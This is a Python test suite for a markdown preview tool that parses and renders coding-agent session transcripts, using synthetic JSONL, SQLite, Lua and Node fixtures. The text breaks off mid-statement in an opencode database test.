#!/usr/bin/env python3
"""Unit and isolated integration tests for rex-md-preview."""

import contextlib
import io
import json
import os
import re
import select
import shutil
import signal
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Dict, Iterable, List, Optional, Tuple
from unittest import mock

BIN_DIR = Path(__file__).resolve().parent.parent / "bin"
REPO_DIR = BIN_DIR.parent
sys.path.insert(0, str(BIN_DIR))

import md_template  # noqa: E402
import open_preview  # noqa: E402
import server  # noqa: E402


# ---------------------------------------------------------------------------
# Shared test helpers
# ---------------------------------------------------------------------------

_ENV_ISOLATION_KEYS = (
    "REX_MD_PREVIEW_STATE_DIR",
    "REX_MD_PREVIEW_IDLE_TIMEOUT",
    "REX_MD_PREVIEW_LANG",
    "PANDOC_PATH",
    "CLAUDE_CONFIG_DIR",
    "CODEX_HOME",
    "PI_CODING_AGENT_DIR",
    "XDG_DATA_HOME",
    "XDG_CONFIG_HOME",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "http_proxy",
    "https_proxy",
    "all_proxy",
)


def _write_jsonl(path: Path, records: Iterable[Dict[str, Any]]) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("".join(json.dumps(r) + "\n" for r in records), encoding="utf-8")
    return path


def _clean_env(**overrides: Optional[str]) -> Dict[str, str]:
    env = dict(os.environ)
    for key in _ENV_ISOLATION_KEYS:
        env.pop(key, None)
    env["NO_PROXY"] = "127.0.0.1,localhost"
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    for key, val in overrides.items():
        if val is None:
            env.pop(key, None)
        else:
            env[key] = val
    return env


def _fresh_caches(case: unittest.TestCase) -> None:
    old_sess = server._SESSION_CACHE
    old_rend = server._RENDER_CACHE
    server._SESSION_CACHE = {}
    server._RENDER_CACHE = {}

    def _restore() -> None:
        server._SESSION_CACHE = old_sess
        server._RENDER_CACHE = old_rend

    case.addCleanup(_restore)


@contextlib.contextmanager
def _http_server(handler_cls, poll_interval: float = 0.01):
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler_cls)
    thread = threading.Thread(
        target=httpd.serve_forever,
        kwargs={"poll_interval": poll_interval},
        daemon=True,
    )
    thread.start()
    try:
        yield httpd, httpd.server_address[1]
    finally:
        httpd.shutdown()
        thread.join(timeout=2.0)
        httpd.server_close()


def _http_get(url: str, headers: Optional[Dict[str, str]] = None, timeout: float = 3.0) -> Tuple[int, Any, str]:
    req = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.status, resp.headers, resp.read().decode("utf-8")


def _http_expect_error(
    url: str,
    *,
    method: str = "GET",
    headers: Optional[Dict[str, str]] = None,
    timeout: float = 2.0,
) -> int:
    req = urllib.request.Request(url, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=timeout):
            raise AssertionError(f"expected HTTPError for {method} {url}")
    except urllib.error.HTTPError as exc:
        try:
            return exc.code
        finally:
            exc.close()


def _make_claude_fixture(root: Path, *, include_secret: bool = False) -> Path:
    proj = root / "projects" / "demo"
    sid = "33333333-3333-3333-3333-333333333333"
    secret = " Example token `sk-ant-1234567890abcdefghijklmnop`." if include_secret else ""
    records = [
        {
            "type": "user",
            "sessionId": sid,
            "cwd": "/work/demo",
            "gitBranch": "main",
            "timestamp": "2026-12-25T10:00:00Z",
            "message": {"role": "user", "content": "Patch config"},
        },
        {
            "type": "assistant",
            "timestamp": "2026-12-25T10:00:02Z",
            "message": {
                "role": "assistant",
                "model": "claude-sonnet-5-6",
                "content": [
                    {"type": "thinking", "thinking": "Need to edit cfg.py"},
                    {
                        "type": "tool_use",
                        "id": "tu1",
                        "name": "Edit",
                        "input": {"file_path": "cfg.py", "old_string": "A = 1\n", "new_string": "A = 2\n"},
                    },
                    {"type": "text", "text": f"Done.{secret}"},
                ],
            },
        },
        {
            "type": "user",
            "timestamp": "2026-12-25T10:00:03Z",
            "message": {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "tu1", "content": "ok"}]},
        },
        {
            "type": "user",
            "timestamp": "2026-12-25T10:01:00Z",
            "message": {"role": "user", "content": "Second question"},
        },
        {
            "type": "assistant",
            "timestamp": "2026-12-25T10:01:02Z",
            "message": {"role": "assistant", "content": [{"type": "text", "text": "Second answer"}]},
        },
    ]
    return _write_jsonl(proj / f"{sid}.jsonl", records)


def _find_offline_lua() -> Optional[List[str]]:
    for cand in ("lua5.4", "lua"):
        exe = shutil.which(cand)
        if exe:
            return [exe]
    pandoc = shutil.which("pandoc")
    if pandoc:
        return [pandoc, "lua"]
    return None


def _run_node(case: unittest.TestCase, harness_js: str, extra_js: Optional[str] = None) -> str:
    node_bin = shutil.which("node")
    if not node_bin:
        case.skipTest("node not available")
    with tempfile.TemporaryDirectory() as td:
        h_path = Path(td) / "harness.js"
        h_path.write_text(harness_js, encoding="utf-8")
        cmd = [node_bin, str(h_path)]
        if extra_js is not None:
            js_path = Path(td) / "script.js"
            js_path.write_text(extra_js, encoding="utf-8")
            cmd.append(str(js_path))
        res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=10)
        case.assertEqual(res.returncode, 0, msg=res.stderr or res.stdout)
        return res.stdout


_NODE_DOM_PREAMBLE = r"""
const fs = require('fs');
const vm = require('vm');
const mkEl = (tag, attrs = {}) => {
  const listeners = {};
  const cls = new Set();
  const el = {
    tagName: tag.toUpperCase(),
    textContent: '',
    innerHTML: '',
    disabled: false,
    href: '',
    checked: false,
    value: '',
    style: {},
    parentElement: { style: {} },
    children: [],
    classList: {
      add: (...cs) => cs.forEach((c) => cls.add(c)),
      remove: (...cs) => cs.forEach((c) => cls.delete(c)),
      toggle: (c, on) => on === undefined
        ? (cls.has(c) ? (cls.delete(c), false) : (cls.add(c), true))
        : (on ? (cls.add(c), true) : (cls.delete(c), false)),
      contains: (c) => cls.has(c),
    },
    getAttribute: (k) => (k in attrs ? attrs[k] : null),
    setAttribute: (k, v) => { attrs[k] = String(v); },
    hasAttribute: (k) => k in attrs,
    addEventListener: (ev, fn) => { (listeners[ev] ||= []).push(fn); },
    dispatch: async (ev, e = {}) => { for (const fn of (listeners[ev] || [])) await fn(e); },
    querySelectorAll: () => [],
    querySelector: () => null,
    prepend: () => {},
    appendChild: () => {},
    replaceChildren: () => {},
    closest: () => null,
    getBoundingClientRect: () => ({ top: 100 }),
    focus: () => {},
    select: () => {},
  };
  return el;
};
const createStorage = (backing, throws = false) => ({
  getItem: (k) => {
    if (throws) throw new Error('storage blocked');
    return k in backing ? backing[k] : null;
  },
  setItem: (k, v) => {
    if (throws) throw new Error('storage blocked');
    backing[k] = String(v);
  },
});
const makePageEnv = ({ els, meta, store = {}, storageThrows = false, fetchImpl, writeText, docListeners = {}, i18n = {}, timers = null, viewLinks = [] }) => {
  const bodyCls = new Set();
  const doc = {
    hidden: false,
    body: {
      classList: {
        add: (c) => bodyCls.add(c),
        remove: (c) => bodyCls.delete(c),
        toggle: (c, on) => on === undefined
          ? (bodyCls.has(c) ? (bodyCls.delete(c), false) : (bodyCls.add(c), true))
          : (on ? (bodyCls.add(c), true) : (bodyCls.delete(c), false)),
        contains: (c) => bodyCls.has(c),
      },
      appendChild: () => {},
      removeChild: () => {},
    },
    getElementById: (id) => els[id] || null,
    querySelectorAll: (sel) => sel === '.doc-actions .segmented a[data-view]' ? viewLinks : [],
    querySelector: () => null,
    createElement: (tag) => mkEl(tag),
    addEventListener: (ev, fn) => { (docListeners[ev] ||= []).push(fn); },
    execCommand: () => false,
  };
  const ctx = {
    window: {
      __REX_PREVIEW__: meta,
      __REX_I18N__: Object.assign({
        tmpl_desc_standard: 's',
        tmpl_desc_clean: 'c',
        tmpl_desc_obsidian: 'o',
        tmpl_desc_handoff: 'h',
        preview_stats: '{lines}',
        copied_template: 'Copied {name}',
        copy_failed: 'Copy failed',
        preview_failed: 'fail',
      }, i18n),
      scrollY: 0,
      innerHeight: 800,
      isSecureContext: true,
      addEventListener: () => {},
    },
    document: doc,
    navigator: { clipboard: { writeText: writeText || (async () => {}) } },
    localStorage: createStorage(store, storageThrows),
    sessionStorage: {
      getItem: () => { throw new Error('sessionStorage must not be used'); },
      setItem: () => { throw new Error('sessionStorage must not be used'); },
    },
    getComputedStyle: () => ({ top: '0', transform: 'none', overflowY: 'visible' }),
    matchMedia: () => ({ matches: false }),
    MutationObserver: class { observe() {} },
    ResizeObserver: class { observe() {} },
    fetch: fetchImpl || (async () => ({ ok: true, json: async () => ({}) })),
    setTimeout: timers ? timers.setTimeout : setTimeout,
    clearTimeout: timers ? timers.clearTimeout : clearTimeout,
    URL,
    URLSearchParams,
    console,
  };
  return { ctx, bodyCls, doc };
};
const flushMicrotasks = async (n = 8) => {
  for (let i = 0; i < n; i++) await Promise.resolve();
};
const defer = () => {
  let resolve, reject;
  const promise = new Promise((res, rej) => { resolve = res; reject = rej; });
  return { promise, resolve, reject };
};
"""


class _DomInspector(HTMLParser):
    """Collect tags, attributes, scripts, and visible text outside style/script."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.tags: List[Tuple[str, Dict[str, Optional[str]]]] = []
        self.scripts: List[Tuple[Optional[str], str]] = []
        self.diff_texts: List[str] = []
        self.visible_text: List[str] = []
        self._in_skip = 0
        self._in_script = False
        self._script_nonce: Optional[str] = None
        self._script_buf: List[str] = []
        self._diff_depth = 0
        self._diff_buf: List[str] = []

    def handle_starttag(self, tag: str, attrs: List[Tuple[str, Optional[str]]]) -> None:
        low = tag.lower()
        attr_map = {k.lower(): v for k, v in attrs}
        self.tags.append((low, attr_map))
        if low in ("script", "style"):
            self._in_skip += 1
        if low == "script":
            self._in_script = True
            self._script_nonce = attr_map.get("nonce")
            self._script_buf = []
        cls = (attr_map.get("class") or "").split()
        if self._diff_depth > 0:
            self._diff_depth += 1
        elif "diff-view" in cls:
            self._diff_depth = 1
            self._diff_buf = []

    def handle_startendtag(self, tag: str, attrs: List[Tuple[str, Optional[str]]]) -> None:
        self.tags.append((tag.lower(), {k.lower(): v for k, v in attrs}))

    def handle_endtag(self, tag: str) -> None:
        low = tag.lower()
        if low == "script" and self._in_script:
            self.scripts.append((self._script_nonce, "".join(self._script_buf)))
            self._in_script = False
        if low in ("script", "style") and self._in_skip > 0:
            self._in_skip -= 1
        if self._diff_depth > 0:
            self._diff_depth -= 1
            if self._diff_depth == 0:
                self.diff_texts.append("".join(self._diff_buf))

    def handle_data(self, data: str) -> None:
        if self._in_script:
            self._script_buf.append(data)
        if self._in_skip == 0:
            self.visible_text.append(data)
        if self._diff_depth > 0:
            self._diff_buf.append(data)


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------

class TestResumeParsing(unittest.TestCase):
    def test_extract_resume_records_table(self):
        cases = [
            (
                "agy_separate_flag",
                "agy",
                ["agy", "--conversation", "c6b88deb-a3d4-4fab-96f0-8923c113d85f"],
                "/work/app",
                ("agy", "c6b88deb-a3d4-4fab-96f0-8923c113d85f", "/work/app"),
            ),
            (
                "codex_bool_and_value_flags",
                "codex",
                ["codex", "-m", "gpt-6", "resume", "--yolo", "-c", "k=v", "01a2acfa-b022-7bd2-a097-c6a48d70f972"],
                "/work/app",
                ("codex", "01a2acfa-b022-7bd2-a097-c6a48d70f972", "/work/app"),
            ),
            (
                "codex_no_id_after_value_flag",
                "codex",
                ["codex", "resume", "--model", "gpt-6"],
                "/work/app",
                ("codex", None, "/work/app"),
            ),
            (
                "opencode_equals",
                "opencode",
                ["opencode", "--session=ses_abc123XYZ"],
                None,
                ("opencode", "ses_abc123XYZ", None),
            ),
            (
                "opencode_short_flag",
                "opencode",
                ["opencode", "-s", "ses_short99"],
                "/work/oc",
                ("opencode", "ses_short99", "/work/oc"),
            ),
            (
                "claude_resume",
                "claude",
                ["claude", "--resume", "11111111-1111-1111-1111-111111111111"],
                "/work/cl",
                ("claude", "11111111-1111-1111-1111-111111111111", "/work/cl"),
            ),
            (
                "pi_session",
                "pi",
                ["pi", "--session", "/tmp/sess.jsonl"],
                "/work/pi",
                ("pi", "/tmp/sess.jsonl", "/work/pi"),
            ),
        ]
        for label, program, argv, cwd, expected in cases:
            with self.subTest(case=label):
                rec: Dict[str, Any] = {"chosen": True, "program": program, "command": argv}
                if cwd is not None:
                    rec["cwd"] = cwd
                self.assertEqual(open_preview._from_resume_records([rec]), expected)

        # Fallback to reported_command when command has no resume flag.
        self.assertEqual(
            open_preview._from_resume_records([
                {
                    "chosen": True,
                    "program": "claude",
                    "command": ["claude"],
                    "reported_command": ["claude", "-r", "22222222-2222-2222-2222-222222222222"],
                }
            ]),
            ("claude", "22222222-2222-2222-2222-222222222222", None),
        )

    def test_resume_records_prefer_fg_pid_same_agent_and_reject_stale_mismatch(self):
        # Same agent, opposite chosen flag: owner.pid MUST win over chosen=True.
        records = [
            {
                "chosen": True,
                "owner": {"pid": 111},
                "program": "agy",
                "cwd": "/work/stale",
                "command": ["agy", "--conversation", "11111111-1111-1111-1111-111111111111"],
            },
            {
                "chosen": False,
                "owner": {"pid": 222},
                "program": "agy",
                "cwd": "/work/live",
                "command": ["agy", "--conversation", "22222222-2222-2222-2222-222222222222"],
            },
        ]
        self.assertEqual(
            open_preview._from_resume_records(records, fg_pid=222, fg_agent="agy"),
            ("agy", "22222222-2222-2222-2222-222222222222", "/work/live"),
        )

        # Cross-agent stale record with non-matching PID returns (None, None, None).
        stale = [
            {
                "chosen": True,
                "owner": {"pid": 999},
                "program": "claude",
                "cwd": "/work/old",
                "command": ["claude", "--resume", "33333333-3333-3333-3333-333333333333"],
            }
        ]
        self.assertEqual(
            open_preview._from_resume_records(stale, fg_pid=444, fg_agent="agy"),
            (None, None, None),
        )

        # Matching owner.pid overrides agent mismatch (e.g. wrapper process name).
        self.assertEqual(
            open_preview._from_resume_records(stale, fg_pid=999, fg_agent="agy"),
            ("claude", "33333333-3333-3333-3333-333333333333", "/work/old"),
        )


class TestIosPaneResolution(unittest.TestCase):
    def _build_lua_script(self) -> str:
        init_lua = str(REPO_DIR / "init.lua")
        return f"""
local mod = dofile({json.dumps(init_lua)})
local ios, mac, sid = "client:ios", "client:mac", "session:s1"
local term = "com.superlogical.terminal"

local function blk(id, owner, win)
  return {{ block_id = id, owner = owner, placement = "placed", window_id = win, creator_name = term }}
end
local function sz(...)
  local d = {{}}
  for i = 1, select("#", ...), 2 do
    d[#d + 1] = {{ client_id = select(i, ...), updated_at = select(i + 1, ...) }}
  end
  return {{ desired = d }}
end
local function check(name, ctx, blocks, sizes, windows, active_win, expected)
  local got = mod._ios_shown_block(ctx, {{
    list_blocks = function() return blocks and {{ blocks = blocks }} or nil end,
    get_size = function(_, bid) return sizes and sizes[bid] or nil end,
    get_view = function() return {{ windows = windows or {{}}, active_window_id = active_win }} end,
  }})
  assert(got == expected, name .. ": expected " .. tostring(expected) .. ", got " .. tostring(got))
end

local t0 = "2026-12-25T06:40:00-08:00"
local t1 = "2026-12-25T06:50:00-08:00"
local t2 = "2026-12-25T06:55:00-08:00"
local t3 = "2026-12-25T12:27:42.656137-08:00"

local cases = {{
  {{ "1_split_only_left_sized",
    {{ session_id = sid, client_id = ios, block_id = "r" }},
    {{ blk("l", ios, "w1"), blk("r", ios, "w1") }},
    {{ l = sz(ios, t2, mac, t0), r = sz(mac, t1) }},
    {{ {{ window_id = "w1", focused_block_id = "r" }} }}, nil, "l" }},
  {{ "2_split_ctx_already_sized_trusted",
    {{ session_id = sid, client_id = ios, block_id = "r" }},
    {{ blk("l", ios, "w1"), blk("r", ios, "w1") }},
    {{ l = sz(ios, t2), r = sz(ios, t1) }},
    {{ {{ window_id = "w1", focused_block_id = "r" }} }}, "w1", "r" }},
  {{ "3_split_client_local_ctx",
    {{ session_id = sid, client_id = ios, block_id = "l" }},
    {{ blk("l", ios, "w1"), blk("r", ios, "w1") }},
    {{ l = sz(ios, t1), r = sz(ios, t2) }},
    {{ {{ window_id = "w1", focused_block_id = "r" }} }}, nil, "l" }},
  {{ "4_multitab_switch_back_trusted",
    {{ session_id = sid, client_id = ios, block_id = "tab1" }},
    {{ blk("tab1", ios, "w1"), blk("tab2", ios, "w2") }},
    {{ tab1 = sz(ios, t0), tab2 = sz(ios, t2) }},
    {{ {{ window_id = "w1", focused_block_id = "tab1" }}, {{ window_id = "w2", focused_block_id = "tab2" }} }}, "w1", "tab1" }},
  {{ "5_mac_reclaimed_owner_on_sized_left",
    {{ session_id = sid, client_id = ios, block_id = "r" }},
    {{ blk("l", mac, "w1"), blk("r", ios, "w1") }},
    {{ l = sz(ios, t2), r = sz(mac, t1) }},
    {{ {{ window_id = "w1", focused_block_id = "r" }} }}, nil, "l" }},
  {{ "6_cross_window_unsized_ctx_differs_from_active",
    {{ session_id = sid, client_id = ios, block_id = "cur" }},
    {{ blk("cur", mac, "w_cur"), blk("other", ios, "w_other") }},
    {{ other = sz(ios, t3) }},
    {{ {{ window_id = "w_cur", focused_block_id = "cur" }}, {{ window_id = "w_other", focused_block_id = "other" }} }}, "w_other", "cur" }},
  {{ "7_regression_target_vs_sibling_and_other_tab",
    {{ session_id = sid, client_id = ios, block_id = "target" }},
    {{ blk("target", mac, "w195"), blk("sibling", nil, "w195"), blk("other", mac, "w193") }},
    {{ target = sz(ios, t1, mac, t0), sibling = sz(ios, t2), other = sz(ios, t3) }},
    {{ {{ window_id = "w195", focused_block_id = "target" }}, {{ window_id = "w193", focused_block_id = "other" }} }}, "w195", "target" }},
  {{ "8_no_timestamps_prefers_active_window_regardless_of_order",
    {{ session_id = sid, client_id = ios, block_id = "unplaced" }},
    {{ blk("a", ios, "wa"), blk("b", ios, "wb") }},
    {{}},
    {{ {{ window_id = "wa", focused_block_id = "a" }}, {{ window_id = "wb", focused_block_id = "b" }} }}, "wb", "b" }},
  {{ "9_tie_break_prefers_ios_owned",
    {{ session_id = sid, client_id = ios, block_id = "unplaced" }},
    {{ blk("a", mac, "w1"), blk("b", ios, "w1") }},
    {{ a = sz(ios, t2), b = sz(ios, t2) }},
    {{ {{ window_id = "w1", focused_block_id = "a" }} }}, "w1", "b" }},
  {{ "10_missing_list_blocks_falls_back_to_ctx",
    {{ session_id = sid, client_id = ios, block_id = "ctx_blk" }},
    nil, {{}}, {{}}, nil, "ctx_blk" }},
}}

for _, c in ipairs(cases) do
  check(c[1], c[2], c[3], c[4], c[5], c[6], c[7])
end
return {{ ok = true, cases = #cases }}
"""

    def test_ios_shown_block_offline_lua(self):
        lua_cmd = _find_offline_lua()
        if not lua_cmd:
            self.skipTest("no offline lua runner (lua / pandoc lua) available")
        res = subprocess.run(
            [*lua_cmd, "-e", self._build_lua_script()],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            timeout=10,
        )
        self.assertEqual(res.returncode, 0, msg=res.stderr or res.stdout)

    def test_ios_shown_block_live_rex_smoke(self):
        if os.environ.get("REX_MD_PREVIEW_LIVE_REX_TESTS") != "1":
            self.skipTest("set REX_MD_PREVIEW_LIVE_REX_TESTS=1 to run Lua inside the live Rex server")
        rex_bin = shutil.which("rex")
        if not rex_bin:
            self.skipTest("rex CLI not available")
        res = subprocess.run(
            [rex_bin, "--autostart=false", "do", "-e", self._build_lua_script()],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            timeout=10,
        )
        self.assertEqual(res.returncode, 0, msg=res.stderr or res.stdout)
        self.assertEqual(json.loads(res.stdout), {"ok": True, "cases": 10})


class TestParsersAndRendering(unittest.TestCase):
    def test_parse_agy_fifo_pairing_and_numeric_diff(self):
        with tempfile.TemporaryDirectory() as td:
            fp = _write_jsonl(
                Path(td) / "transcript_full.jsonl",
                [
                    {"type": "USER_INPUT", "created_at": "2026-12-25T10:00:00Z", "content": "<USER_REQUEST>\nRefactor app\n</USER_REQUEST>"},
                    {
                        "type": "PLANNER_RESPONSE",
                        "created_at": "2026-12-25T10:00:02Z",
                        "model": "gemini-4-neon",
                        "thinking": "Check diff",
                        "content": "Updated app.py",
                        "tool_calls": [
                            {"name": "edit_file", "args": {"Path": "src/app.py", "Target": "1", "Replacement": "2"}},
                            {"name": "run_command", "args": {"CommandLine": "pytest -q", "Extra": '{"nested": true}'}},
                        ],
                    },
                    {"type": "GENERIC", "created_at": "2026-12-25T10:00:03Z", "status": "DONE", "content": "Applied edit"},
                    {"type": "GENERIC", "created_at": "2026-12-25T10:00:04Z", "status": "DONE", "exit_code": 1, "content": "1 failed"},
                ],
            )
            turns, raw = server._parse_agy_with_meta(str(fp))
            meta = server._finalize_meta("agy", str(fp), turns, raw)
            self.assertEqual(meta["model"], "gemini-4-neon")
            self.assertEqual(meta["files_touched"], ["src/app.py"])
            self.assertEqual(meta["error_count"], 1)
            self.assertEqual(turns[0]["prompt"], "Refactor app")
            self.assertEqual(turns[0]["thinking"], ["Check diff"])
            self.assertEqual(turns[0]["tools"][0]["category"], "edit")
            self.assertEqual(turns[0]["tools"][0]["output"], "Applied edit")
            self.assertEqual(turns[0]["tools"][0]["status"], "ok")
            # Plain numeric strings "1"/"2" must NOT be JSON-decoded into ints (breaks diff).
            self.assertIn("-1", turns[0]["tools"][0]["diff"])
            self.assertIn("+2", turns[0]["tools"][0]["diff"])
            self.assertEqual(turns[0]["tools"][1]["input"], "pytest -q")
            self.assertEqual(turns[0]["tools"][1]["status"], "error")
            self.assertEqual(turns[0]["tools"][1]["output"], "1 failed")

    def test_parse_claude_filters_and_sidechain_metadata_isolation(self):
        with tempfile.TemporaryDirectory() as td:
            fp = _write_jsonl(
                Path(td) / "sess.jsonl",
                [
                    {
                        "type": "user",
                        "gitBranch": "main",
                        "version": "1.0.0",
                        "aiTitle": "Main title",
                        "timestamp": "2026-12-25T10:00:00Z",
                        "message": {"role": "user", "content": "Hello <system-reminder>secret</system-reminder>"},
                    },
                    {
                        "type": "assistant",
                        "timestamp": "2026-12-25T10:00:02Z",
                        "message": {"role": "assistant", "content": [{"type": "text", "text": "Hi there"}]},
                    },
                    {
                        "type": "user",
                        "isCompactSummary": True,
                        "timestamp": "2026-12-25T10:00:03Z",
                        "message": {"role": "user", "content": "This session is being continued"},
                    },
                    {
                        "type": "user",
                        "isSidechain": True,
                        "gitBranch": "side",
                        "version": "9.9.9",
                        "aiTitle": "Side title",
                        "timestamp": "2026-12-25T10:00:04Z",
                        "message": {"role": "user", "content": "Side prompt"},
                    },
                ],
            )
            turns, raw = server._parse_claude_with_meta(str(fp))
            self.assertEqual(len(turns), 1)
            self.assertEqual(turns[0]["prompt"], "Hello")
            self.assertEqual(turns[0]["replies"], ["Hi there"])
            self.assertEqual(raw["git_branch"], "main")
            self.assertEqual(raw["cli_version"], "1.0.0")
            self.assertEqual(raw["title"], "Main title")

    def test_parse_claude_mixed_tool_result_and_followup_text(self):
        with tempfile.TemporaryDirectory() as td:
            fp = _write_jsonl(
                Path(td) / "mixed.jsonl",
                [
                    {"type": "user", "timestamp": "2026-12-25T10:00:00Z", "message": {"role": "user", "content": "Initial task"}},
                    {
                        "type": "assistant",
                        "timestamp": "2026-12-25T10:00:01Z",
                        "message": {
                            "role": "assistant",
                            "content": [
                                {"type": "tool_use", "id": "t1", "name": "Bash", "input": {"command": "echo ok"}},
                                {"type": "text", "text": "First reply"},
                            ],
                        },
                    },
                    {
                        "type": "user",
                        "timestamp": "2026-12-25T10:00:02Z",
                        "message": {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "t1", "content": "ok"}]},
                    },
                    {
                        "type": "user",
                        "timestamp": "2026-12-25T10:00:03Z",
                        "message": {
                            "role": "user",
                            "content": [
                                {"type": "tool_result", "tool_use_id": "t1", "content": "second output"},
                                {"type": "text", "text": "Follow-up question"},
                            ],
                        },
                    },
                    {
                        "type": "assistant",
                        "timestamp": "2026-12-25T10:00:04Z",
                        "message": {"role": "assistant", "content": [{"type": "text", "text": "Second reply"}]},
                    },
                ],
            )
            turns, _ = server._parse_claude_with_meta(str(fp))
            self.assertEqual(len(turns), 2)
            self.assertEqual(turns[0]["prompt"], "Initial task")
            self.assertEqual(turns[0]["replies"], ["First reply"])
            self.assertEqual(len(turns[0]["tools"]), 1)
            self.assertEqual(turns[0]["tools"][0]["status"], "ok")
            self.assertEqual(turns[0]["tools"][0]["output"], "ok\n\nsecond output")
            self.assertEqual(turns[1]["prompt"], "Follow-up question")
            self.assertEqual(turns[1]["tools"], [])
            self.assertEqual(turns[1]["replies"], ["Second reply"])

    def test_parse_codex_qa_metadata_and_out_of_order_tool_results(self):
        with tempfile.TemporaryDirectory() as td:
            fp = _write_jsonl(
                Path(td) / "rollout-11111111-1111-1111-1111-111111111111.jsonl",
                [
                    {"type": "session_meta", "timestamp": "2026-12-25T11:00:00Z", "payload": {"id": "11111111-1111-1111-1111-111111111111", "cwd": "/work/demo", "cli_version": "0.177.4", "git": {"branch": "feat/md"}}},
                    {"type": "turn_context", "timestamp": "2026-12-25T11:00:01Z", "payload": {"model": "gpt-6.3-astra"}},
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:01Z", "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "# AGENTS.md instructions"}]}},
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:01Z", "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "<environment_context>local</environment_context>"}]}},
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:02Z", "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "Patch server"}]}},
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:03Z", "payload": {"type": "custom_tool_call", "call_id": "c_patch", "name": "apply_patch", "input": "*** Begin Patch\n*** Update File: bin/server.py\n@@\n-old\n+new\n*** End Patch"}},
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:03Z", "payload": {"type": "function_call", "call_id": "c_test", "name": "exec_command", "arguments": json.dumps({"cmd": "pytest"})}},
                    # Return outputs out of order so call_id matching is actually exercised.
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:04Z", "payload": {"type": "function_call_output", "call_id": "c_test", "output": "Exit code: 2\nboom"}},
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:04Z", "payload": {"type": "custom_tool_call_output", "call_id": "c_patch", "output": "Success"}},
                    {"type": "response_item", "timestamp": "2026-12-25T11:00:05Z", "payload": {"type": "message", "role": "assistant", "content": [{"type": "output_text", "text": "Patched."}]}},
                ],
            )
            turns, raw = server._parse_codex_with_meta(str(fp))
            meta = server._finalize_meta("codex", str(fp), turns, raw)
            self.assertEqual(len(turns), 1)
            self.assertEqual(turns[0]["prompt"], "Patch server")
            self.assertEqual(turns[0]["replies"], ["Patched."])
            self.assertEqual(meta["model"], "gpt-6.3-astra")
            self.assertEqual(meta["cwd"], "/work/demo")
            self.assertEqual(meta["git_branch"], "feat/md")
            self.assertEqual(meta["files_touched"], ["bin/server.py"])
            self.assertEqual(meta["error_count"], 1)
            self.assertEqual(meta["resume_command"], "codex resume 11111111-1111-1111-1111-111111111111")
            patch_tl, test_tl = turns[0]["tools"]
            self.assertIn("*** Update File: bin/server.py", patch_tl["diff"])
            self.assertEqual(patch_tl["output"], "Success")
            self.assertEqual(patch_tl["status"], "ok")
            self.assertEqual(test_tl["output"], "Exit code: 2\nboom")
            self.assertEqual(test_tl["status"], "error")

    def test_parse_pi_branch_model_isolation(self):
        with tempfile.TemporaryDirectory() as td:
            fp = _write_jsonl(
                Path(td) / "pi.jsonl",
                [
                    {"type": "session", "id": "pi-1", "cwd": "/work/pi", "timestamp": "2026-12-25T10:00:00Z"},
                    {"type": "model_change", "id": "m_other", "parentId": "root", "modelId": "unselected-branch-model"},
                    {"type": "message", "id": "u1", "parentId": None, "timestamp": "2026-12-25T10:00:01Z", "message": {"role": "user", "content": [{"type": "text", "text": "Active prompt"}]}},
                    {"type": "message", "id": "a1", "parentId": "u1", "timestamp": "2026-12-25T10:00:02Z", "message": {"role": "assistant", "content": [{"type": "text", "text": "Active reply"}]}},
                ],
            )
            turns, raw = server._parse_pi_with_meta(str(fp))
            self.assertEqual(len(turns), 1)
            self.assertEqual(turns[0]["prompt"], "Active prompt")
            self.assertNotIn("model", raw)

    def test_parse_opencode_v1_v2_batch_discovery_and_wal(self):
        _fresh_caches(self)
        with tempfile.TemporaryDirectory() as td:
            xdg = Path(td) / "xdg"
            db_dir = xdg / "opencode"
            db_dir.mkdir(parents=True)
            db_path = db_dir / "opencode.db"
            now = time.time()
            conn = sqlite3.connect(str(db_path))
            try:
                conn.executescript(
                    """
                    CREATE TABLE session (id TEXT PRIMARY KEY, title TEXT, directory TEXT, time_updated REAL);
                    CREATE TABLE message (id TEXT PRIMARY KEY, session_id TEXT, data TEXT, time_created REAL);
                    CREATE TABLE part (id TEXT PRIMARY KEY, message_id TEXT, data TEXT, time_created REAL);
                    CREATE TABLE session_v2 (id TEXT PRIMARY KEY, title TEXT, time_updated REAL);
                    CREATE TABLE session_message (session_id TEXT, seq INTEGER, role TEXT, data TEXT, time_created REAL);
                    """
                )
                conn.execute("INSERT INTO session VALUES ('ses_v1test', 'V1 Title', '/tmp', ?)", (now,))
                for i in range(1, 13):
                    role = "user" if i % 2 == 1 else "assistant"
                    conn.execute("INSERT INTO message VALUES (?, 'ses_v1test', ?, ?)", (f"m{i}", json.dumps({"role": role}), now + i))
                    conn.execute("INSERT INTO part VALUES (?, ?, ?, ?)", (f"p{i}", f"m{i}", json.dumps({"type": "text", "text": f"msg {i}"}), now + i))
                conn.execute("INSERT INTO session_v2 VALUES ('ses_v2nodir', 'V2 No Dir', ?)", (now + 20,))
                conn.execute(
